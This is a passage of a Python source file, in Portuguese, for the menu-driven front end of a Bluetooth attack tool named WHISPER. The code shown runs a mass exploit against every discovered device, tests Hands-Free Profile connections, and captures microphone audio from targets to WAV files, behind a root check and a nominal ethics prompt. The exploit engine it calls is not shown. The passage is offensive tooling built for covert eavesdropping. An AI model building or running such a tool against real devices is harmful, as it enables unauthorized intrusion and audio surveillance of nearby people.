        confirm = input(f"\n{self.COLOR['RED']}Digite 'EXPLOIT EM MASSA' para prosseguir: {self.COLOR['RESET']}").strip()

        if confirm == "EXPLOIT EM MASSA":
            results = []

            for i, device in enumerate(self.current_devices, 1):
                print(f"\n{self.COLOR['BLUE']}{'='*50}{self.COLOR['RESET']}")
                print(f"{self.COLOR['BOLD']}Dispositivo {i}/{len(self.current_devices)}: {device.name}{self.COLOR['RESET']}")
                print(f"{self.COLOR['BLUE']}{'='*50}{self.COLOR['RESET']}")

                print(f"{self.COLOR['CYAN']}Vulnerabilidade: {device.vulnerability_status}{self.COLOR['RESET']}")
                print(f"{self.COLOR['CYAN']}Pontuação: {device.vulnerability_score}/100{self.COLOR['RESET']}")

                print(f"{self.COLOR['YELLOW']}Tentando exploit...{self.COLOR['RESET']}")

                exploit_results = await self.engine.exploit_device(device.address, device.name)

                if exploit_results.get("success"):
                    self.print_success(f"Exploit bem-sucedido para {device.name}")
                    results.append({
                        "device": device.to_dict(),
                        "success": True,
                        "details": exploit_results
                    })
                else:
                    self.print_warning(f"Exploit falhou para {device.name}")
                    results.append({
                        "device": device.to_dict(),
                        "success": False,
                        "details": exploit_results
                    })

            print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
            print(f"{self.COLOR['BOLD']}RESUMO DO EXPLOIT EM MASSA{self.COLOR['RESET']}")
            print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

            successful = sum(1 for r in results if r["success"])
            failed = len(results) - successful

            print(f"\n{self.COLOR['YELLOW']}Total de dispositivos: {len(results)}{self.COLOR['RESET']}")
            print(f"{self.COLOR['GREEN']}Explorados com sucesso: {successful}{self.COLOR['RESET']}")
            print(f"{self.COLOR['RED']}Falhas: {failed}{self.COLOR['RESET']}")

            if successful > 0:
                print(f"\n{self.COLOR['YELLOW']}Dispositivos vulneráveis encontrados:{self.COLOR['RESET']}")
                for result in results:
                    if result["success"]:
                        device = result["device"]
                        print(f"  {self.COLOR['GREEN']}✓{self.COLOR['RESET']} {device['name']} ({device['address']})")

                        details = result["details"]
                        if details.get("exploit_result") and "HFP" in details["exploit_result"]:
                            print(f"    {self.COLOR['RED']}⚠️  ACESSO HFP OBTIDO{self.COLOR['RESET']}")

            try:
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                results_file = f"{self.engine.results_dir}/exploits/mass_exploit_{timestamp}.json"

                with open(results_file, 'w') as f:
                    json.dump({
                        "timestamp": datetime.now().isoformat(),
                        "total_devices": len(results),
                        "successful": successful,
                        "failed": failed,
                        "results": results
                    }, f, indent=2)

                self.print_success(f"Resultados do exploit em massa salvos em: {results_file}")

            except Exception as e:
                self.print_error(f"Falha ao salvar resultados: {e}")

        else:
            self.print_warning("Exploit em massa cancelado")

        input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")

    def _prompt_device_address(self) -> Optional[str]:
        """Permite ao usuário escolher um dispositivo descoberto ou digitar um MAC."""
        if self.current_devices:
            print(f"\n{self.COLOR['CYAN']}Dispositivos descobertos:{self.COLOR['RESET']}")
            for i, device in enumerate(self.current_devices, 1):
                print(f"  {self.COLOR['GREEN']}{i}.{self.COLOR['RESET']} {device.name} ({device.address})")
            prompt = "Número do dispositivo ou endereço MAC: "
        else:
            prompt = "Endereço MAC do dispositivo (XX:XX:XX:XX:XX:XX): "

        raw = input(f"\n{self.COLOR['CYAN']}{prompt}{self.COLOR['RESET']}").strip()
        if not raw:
            self.print_error("Nenhum dispositivo informado")
            return None

        if raw.isdigit() and self.current_devices:
            idx = int(raw) - 1
            if 0 <= idx < len(self.current_devices):
                return self.current_devices[idx].address
            self.print_error("Número de dispositivo inválido")
            return None

        address = raw.upper()
        mac_pattern = re.compile(r'^([0-9A-F]{2}:){5}[0-9A-F]{2}$')
        if not mac_pattern.match(address):
            self.print_error("Formato de endereço MAC inválido (esperado XX:XX:XX:XX:XX:XX)")
            return None
        return address

    async def handle_hfp_test(self):
        """Testa a conectividade HFP (Hands-Free Profile) em um dispositivo."""
        if not ENGINE_AVAILABLE:
            self.print_error("Motor de exploit não disponível")
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        self.clear_screen()
        self.print_banner()
        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        print(f"{self.COLOR['BOLD']}TESTE DE CONEXÃO HFP{self.COLOR['RESET']}")
        print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

        address = self._prompt_device_address()
        if not address:
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        self.print_info(f"Testando conexão HFP com {address}...")
        try:
            results = await self.engine.test_hfp_connection(address)

            for step in results.get("steps", []):
                print(f"  • {step}")

            if results.get("audio_access"):
                self.print_success("ACESSO DE ÁUDIO HFP CONFIRMADO!")
                self.print_warning("⚠️  O acesso ao microfone pode ser possível")
            elif results.get("hfp_available"):
                self.print_warning("HFP conectado, mas nenhum perfil de áudio detectado")
            else:
                self.print_warning("Acesso de áudio HFP não disponível")

            if results.get("error"):
                self.print_error(f"Erro: {results['error']}")
        except Exception as e:
            self.print_error(f"Teste HFP falhou: {e}")

        input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")

    async def handle_capture_audio(self):
        """Tenta capturar áudio de um dispositivo conectado via HFP."""
        if not ENGINE_AVAILABLE:
            self.print_error("Motor de exploit não disponível")
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        self.clear_screen()
        self.print_banner()
        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        print(f"{self.COLOR['BOLD']}CAPTURA DE ÁUDIO{self.COLOR['RESET']}")
        print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        print(f"\n{self.COLOR['YELLOW']}Requer uma conexão HFP estabelecida. Apenas para testes autorizados.{self.COLOR['RESET']}")

        address = self._prompt_device_address()
        if not address:
            input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
            return

        duration_raw = input(f"{self.COLOR['CYAN']}Duração da captura em segundos (1-30, padrão 10): {self.COLOR['RESET']}").strip()
        try:
            duration = int(duration_raw) if duration_raw else 10
        except ValueError:
            duration = 10
        duration = max(1, min(30, duration))

        self.print_info(f"Tentando captura de áudio de {address} por {duration}s...")
        try:
            results = await self.engine.capture_audio(address, duration)

            if results.get("capture_success"):
                self.print_success("CAPTURA DE ÁUDIO BEM-SUCEDIDA!")
                print(f"{self.COLOR['GREEN']}Áudio salvo em: {results['audio_file']}{self.COLOR['RESET']}")
                print(f"{self.COLOR['GREEN']}Tamanho do arquivo: {results.get('file_size', 0)} bytes{self.COLOR['RESET']}")
            else:
                self.print_warning("Captura de áudio falhou")
                if results.get("error"):
                    self.print_error(f"Erro: {results['error']}")
        except Exception as e:
            self.print_error(f"Captura de áudio falhou: {e}")

        input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")

    def handle_scan_history(self):
        """Lista arquivos de resultados de scans, exploits e áudio salvos anteriormente."""
        self.clear_screen()
        self.print_banner()
        print(f"\n{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")
        print(f"{self.COLOR['BOLD']}HISTÓRICO DE SCANS{self.COLOR['RESET']}")
        print(f"{self.COLOR['BLUE']}{'='*70}{self.COLOR['RESET']}")

        import glob
        results_dir = self.engine.results_dir if self.engine else "whisper_results"
        scans = sorted(glob.glob(f"{results_dir}/scans/*.json"))
        exploits = sorted(glob.glob(f"{results_dir}/exploits/*.json"))
        audio = sorted(glob.glob(f"{results_dir}/audio/*.wav"))

        print(f"\n{self.COLOR['CYAN']}Diretório:{self.COLOR['RESET']} {results_dir}/")
        print(f"{self.COLOR['CYAN']}Scans:{self.COLOR['RESET']} {len(scans)} arquivo(s)")
        print(f"{self.COLOR['CYAN']}Exploits:{self.COLOR['RESET']} {len(exploits)} arquivo(s)")
        print(f"{self.COLOR['CYAN']}Capturas de áudio:{self.COLOR['RESET']} {len(audio)} arquivo(s)")

        recent = sorted(scans + exploits, key=os.path.getmtime, reverse=True)[:10]
        if recent:
            print(f"\n{self.COLOR['CYAN']}Resultados mais recentes:{self.COLOR['RESET']}")
            for path in recent:
                mtime = datetime.fromtimestamp(os.path.getmtime(path)).strftime("%Y-%m-%d %H:%M:%S")
                print(f"  • {mtime}  {os.path.basename(path)}")
        else:
            self.print_warning("Nenhum resultado salvo ainda. Execute um scan ou exploit primeiro.")

        input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")

    async def run(self):
        """Loop principal interativo"""
        # Verifica root
        if os.geteuid() != 0:
            self.print_error("O WHISPER requer privilégios de root para operações de Bluetooth")
            self.print_error("Execute com: sudo python whisper.py")
            sys.exit(1)

        # Exibe aviso ético
        if not self.display_ethical_warning():
            self.print_error("Acordo ético não aceito. Saindo.")
            sys.exit(0)

        # Loop principal
        while self.running:
            try:
                choice = self.display_main_menu()

                if choice == "1":
                    await self.handle_scan()
                elif choice == "2":
                    await self.handle_continuous_scan()
                elif choice == "3":
                    await self.handle_target_device()
                elif choice == "4":
                    self.handle_view_devices()
                elif choice == "5":
                    await self.handle_exploit_device()
                elif choice == "6":
                    await self.handle_exploit_all()
                elif choice == "7":
                    await self.handle_hfp_test()
                elif choice == "8":
                    await self.handle_capture_audio()
                elif choice == "9":
                    self.handle_scan_history()
                elif choice == "10":
                    self.current_devices = []
                    self.last_scan_time = None
                    self.print_success("Lista de dispositivos limpa")
                    input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")
                elif choice == "0":
                    self.print_success("Saindo do WHISPER. Mantenha a ética!")
                    self.running = False
                else:
                    self.print_error("Opção inválida")
                    time.sleep(1)

            except KeyboardInterrupt:
                print(f"\n\n{self.COLOR['YELLOW']}Interrompido pelo usuário{self.COLOR['RESET']}")
                confirm = input(f"{self.COLOR['CYAN']}Sair do WHISPER? (s/N): {self.COLOR['RESET']}").lower()
                if confirm == 's':
                    self.running = False
            except Exception as e:
                self.print_error(f"Erro inesperado: {e}")
                import traceback
                traceback.print_exc()
                input(f"\n{self.COLOR['CYAN']}Pressione Enter para continuar...{self.COLOR['RESET']}")


async def main():
    """Ponto de entrada principal"""
    whisper = WhisperTerminal()
    await whisper.run()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n\n{WhisperTerminal().COLOR['YELLOW']}WHISPER encerrado. Mantenha a ética!{WhisperTerminal().COLOR['RESET']}")
    except Exception as e:
        print(f"\n{WhisperTerminal().COLOR['RED']}Erro fatal: {e}{WhisperTerminal().COLOR['RESET']}")
        import traceback
        traceback.print_exc()